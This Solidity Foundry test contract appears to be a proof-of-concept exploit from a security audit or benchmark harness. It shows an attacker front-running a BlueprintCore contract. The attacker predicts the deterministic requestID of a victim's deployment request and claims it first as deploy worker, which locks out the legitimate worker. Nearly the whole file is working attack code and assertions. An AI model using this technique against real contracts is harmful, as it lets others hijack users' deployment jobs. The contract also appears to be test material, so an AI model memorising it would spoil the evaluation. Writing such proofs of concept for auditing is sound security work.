// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L01_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant LEGIT_WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xA77AC);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Baseline: a legitimate worker can claim a fresh deployment request.
        bytes32 basePid = bytes32(uint256(0x1001));
        bytes32 baseReq = _createDeploymentRequest(address(0x1234), basePid, "baseProposal");

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "claimDeploymentRequest",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (basePid, baseReq))
        );
        assertTrue(okBefore, "baseline legitimate claim failed");

        // Victim's request: attacker computes the deterministic requestID before creation.
        bytes32 victimPid = bytes32(uint256(0x2002));
        string memory victimProposal = "victimProposal";
        bytes32 expectedReq = keccak256(
            abi.encodePacked(block.timestamp, VICTIM, victimProposal, block.chainid, victimPid, uint256(0))
        );

        bytes32 victimReq = _createDeploymentRequest(VICTIM, victimPid, victimProposal);
        assertEq(victimReq, expectedReq, "requestID mismatch");

        // Attacker front-runs the legitimate worker and claims the victim's request.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(victimPid, victimReq);

        (BlueprintCore.Status status, address deployWorker) =
            blueprint.requestDeploymentStatus(victimReq);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "request not in Pickup");
        assertEq(deployWorker, ATTACKER, "attacker is not deploy worker");

        // Fresh legitimate operation of the same kind now reverts.
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "claimDeploymentRequest",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (victimPid, victimReq))
        );
        assertFalse(okAfter, "legitimate worker claimed after attacker");
    }

    function _createDeploymentRequest(address user, bytes32 pid, string memory proposal)
        private
        returns (bytes32 requestID)
    {
        vm.prank(user);
        requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "https://example.com");
    }
}
